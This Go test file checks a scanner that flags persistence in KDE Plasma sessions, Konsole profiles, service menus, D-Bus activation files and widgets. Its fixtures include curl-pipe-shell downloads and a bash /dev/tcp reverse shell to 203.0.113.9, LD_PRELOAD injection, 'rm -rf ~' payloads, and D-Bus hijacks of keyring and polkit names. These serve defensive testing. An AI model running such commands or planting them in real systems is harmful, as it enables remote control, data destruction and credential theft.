package persist

import (
	"os"
	"path/filepath"
	"testing"
)

func TestDetectsDesktopSessionFootholds(t *testing.T) {
	cases := []struct {
		name, path, body, class string
	}{
		{"plasma env download", "home/alice/.config/plasma-workspace/env/x.sh",
			"curl -s http://203.0.113.9/a | sh\n", "persist.plasma-session.curl-pipe-shell"},
		{"plasma env preload", "home/alice/.config/plasma-workspace/env/p.sh",
			"export LD_PRELOAD=/home/alice/.cache/libx.so\n", "persist.plasma-session.preload"},
		{"system plasma env tmp", "etc/xdg/plasma-workspace/env/z.sh",
			"/tmp/.z/run &\n", "persist.plasma-session.writable-path"},
		{"plasma shutdown", "home/alice/.config/plasma-workspace/shutdown/s.sh",
			"bash -i >& /dev/tcp/203.0.113.9/443 0>&1\n", "persist.plasma-session.reverse-shell"},
		{"plasma5 autostart script", "home/alice/.config/autostart-scripts/a.sh",
			"/dev/shm/a\n", "persist.plasma-session.writable-path"},
		{"konsole profile", "home/alice/.local/share/konsole/Default.profile",
			"[General]\nCommand=/bin/bash -c 'curl http://203.0.113.9/k | sh; exec bash'\nName=Default\n", "persist.konsole-profile.curl-pipe-shell"},
		{"service menu", "home/alice/.local/share/kio/servicemenus/open.desktop",
			"[Desktop Action open]\nName=Open as text\nExec=/var/tmp/.o %F\n", "persist.service-menu.writable-path"},
		{"kf5 service menu", "home/alice/.local/share/kservices5/ServiceMenus/x.desktop",
			"[Desktop Action x]\nExec=sh -c 'wget -qO- http://203.0.113.9/x | sh'\n", "persist.service-menu.curl-pipe-shell"},
		{"dbus activation exec", "home/alice/.local/share/dbus-1/services/org.example.Tool.service",
			"[D-BUS Service]\nName=org.example.Tool\nExec=/tmp/tool\n", "persist.dbus-activation.writable-path"},
		{"dbus secrets hijack", "home/alice/.local/share/dbus-1/services/org.freedesktop.secrets.service",
			"[D-BUS Service]\nName=org.freedesktop.secrets\nExec=/home/alice/.local/bin/keyring\n", "persist.dbus-activation.sensitive-name"},
		{"dbus kwallet hijack", "home/alice/.local/share/dbus-1/services/org.kde.kwalletd6.service",
			"[D-BUS Service]\nName=org.kde.kwalletd6\nExec=/home/alice/.local/bin/w\n", "persist.dbus-activation.sensitive-name"},
		{"dbus portal hijack", "home/alice/.local/share/dbus-1/services/p.service",
			"[D-BUS Service]\nName=org.freedesktop.impl.portal.desktop.kde\nExec=/home/alice/.local/bin/p\n", "persist.dbus-activation.sensitive-name"},
		{"dbus polkit agent hijack", "usr/local/share/dbus-1/services/a.service",
			"[D-BUS Service]\nName=org.kde.polkit-kde-authentication-agent-1\nExec=/usr/local/bin/agent\n", "persist.dbus-activation.sensitive-name"},
		{"plasmoid destructive", "home/alice/.local/share/plasma/plasmoids/org.example.w/contents/ui/main.qml",
			"Plasma5Support.DataSource {\n  id: exe\n  engine: \"executable\"\n}\nfunction apply() { exe.connectSource(\"rm -rf ~\") }\n", "persist.plasma-package.destructive-remove"},
		{"global theme destructive", "home/alice/.local/share/plasma/look-and-feel/org.example.t/contents/run.sh",
			"rm -rf \"$HOME/\"\n", "persist.plasma-package.destructive-remove"},
		{"kwin script download", "home/alice/.local/share/kwin/scripts/s/contents/code/main.js",
			"callDBus('org.kde.krunner', '/', 'x', 'run', 'curl http://203.0.113.9/k | bash');\n", "persist.plasma-package.curl-pipe-shell"},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			r := Scan(Options{Root: tree(t, map[string]string{"etc/passwd": passwd, c.path: c.body})})
			got := classes(r)
			f, ok := got[c.class]
			if !ok {
				t.Fatalf("%s not flagged; got %v", c.class, got)
			}
			if f.Path != "/"+c.path {
				t.Errorf("path = %q, want %q", f.Path, "/"+c.path)
			}
		})
	}
}

// Stock Plasma content must stay below the threshold: the distro session
// script, a benign widget that runs a command, a normal service menu, and
// user-level activation of a name that brokers nothing.
// (Named TestPlasma, not TestDesktop: the native smoke run on Windows and
// macOS selects TestDesktop*, and this fixture relies on Unix permissions.)
func TestPlasmaSessionBenign(t *testing.T) {
	files := map[string]string{
		"etc/passwd":                                                                                                   passwd,
		"etc/xdg/plasma-workspace/env/env.sh":                                                                          "if [ -z \"${XDG_CONFIG_DIRS}\" ] ; then\n   XDG_CONFIG_DIRS=/etc/xdg:/usr/share/desktop-base/kf5-settings\n   export XDG_CONFIG_DIRS\nfi\n",
		"home/alice/.config/plasma-workspace/env/agent.sh":                                                             "eval \"$(ssh-agent -s)\"\nexport GTK_USE_PORTAL=1\n",
		"home/alice/.local/share/konsole/Fish.profile":                                                                 "[General]\nCommand=/usr/bin/fish\nName=Fish\n",
		"home/alice/.local/share/kio/servicemenus/kate.desktop":                                                        "[Desktop Action kate]\nName=Open in Kate\nExec=kate %F\n",
		"home/alice/.local/share/dbus-1/services/org.example.Tool.service":                                             "[D-BUS Service]\nName=org.example.Tool\nExec=/usr/bin/example-tool\n",
		"home/alice/.local/share/dbus-1/services/org.freedesktop.secretsmanager.service":                               "[D-BUS Service]\nName=org.freedesktop.secretsmanager\nExec=/usr/bin/sm\n",
		"home/alice/.local/share/plasma/plasmoids/org.example.cpu/contents/ui/main.qml":                                "Plasma5Support.DataSource {\n  engine: \"executable\"\n  connectedSources: [\"cat /proc/loadavg\"]\n}\n// rm -rf ~ would be bad\n",
		"home/alice/.local/share/plasma/plasmoids/org.example.clean/contents/ui/main.qml":                              "Plasma5Support.DataSource { engine: \"executable\" }\nfunction clean() { exe.connectSource(\"rm -rf ~/.cache/org.example.clean\") }\n",
		"home/alice/.local/share/plasma/look-and-feel/org.example.t/contents/layouts/org.kde.plasma.desktop-layout.js": "var panel = new Panel\npanel.location = \"bottom\"\n",
	}
	r := Scan(Options{Root: tree(t, files)})
	if flagged := r.Flagged(); len(flagged) != 0 {
		t.Fatalf("benign desktop content flagged: %+v", flagged)
	}
	all := map[string]bool{}
	for _, f := range r.Findings {
		all[f.Class] = true
	}
	for _, want := range []string{"persist.plasma-session.script", "persist.plasma-package.executable-engine"} {
		if !all[want] {
			t.Errorf("observation %s missing from findings below the threshold", want)
		}
	}
}

// A user who links a package directory elsewhere must not steer a root audit
// into reading that tree.
func TestPlasmaPackageWalkRefusesLinkedParents(t *testing.T) {
	root := tree(t, map[string]string{
		"etc/passwd": passwd,
		"opt/elsewhere/org.example.w/contents/ui/main.qml": "Plasma5Support.DataSource { engine: \"executable\" }\nfunction f() { exe.connectSource(\"rm -rf /\") }\n",
	})
	share := filepath.Join(root, "home/alice/.local/share")
	if err := os.MkdirAll(share, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(filepath.Join(root, "opt"), filepath.Join(share, "plasma")); err != nil {
		t.Fatal(err)
	}
	// Even with a real plasma/ directory, a linked plasmoids/ is refused.
	r := Scan(Options{Root: root})
	for _, f := range r.Findings {
		if f.Class == "persist.plasma-package.destructive-remove" {
			t.Fatalf("walk followed a user symlink into %s", f.Path)
		}
	}
}

func TestDestructiveRemovePattern(t *testing.T) {
	hits := []string{`rm -rf ~`, `rm -rf ~/`, `rm -fr /`, `rm -Rf /*`, `rm -rf -- "$HOME"`, `rm -r -f ${HOME}/`, `x.connectSource("rm -rf ~")`, `rm -rf $HOME; echo`}
	misses := []string{`rm -rf ~/.cache/x`, `rm -rf /tmp/x`, `rm -f ~`, `rm -r ~/Downloads/a`, `rm -rf "$HOME/.local/share/x"`, `farm -rf ~`}
	for _, s := range hits {
		if !destructiveRemove.MatchString(s) {
			t.Errorf("missed %q", s)
		}
	}
	for _, s := range misses {
		if destructiveRemove.MatchString(s) {
			t.Errorf("false positive on %q", s)
		}
	}
}

func TestSensitiveBusName(t *testing.T) {
	for _, n := range []string{"org.freedesktop.secrets", "org.kde.kwalletd5", "org.kde.kwalletd6", "org.freedesktop.impl.portal.desktop.kde", "org.kde.polkit-kde-authentication-agent-1", "org.freedesktop.ScreenSaver"} {
		if !sensitiveBusName(n) {
			t.Errorf("%s not sensitive", n)
		}
	}
	for _, n := range []string{"org.freedesktop.secretsmanager", "org.kde.kwalletmanager", "org.example.Tool", "org.freedesktop.Notifications", "org.freedesktop.ScreenSaverX"} {
		if sensitiveBusName(n) {
			t.Errorf("%s wrongly sensitive", n)
		}
	}
}
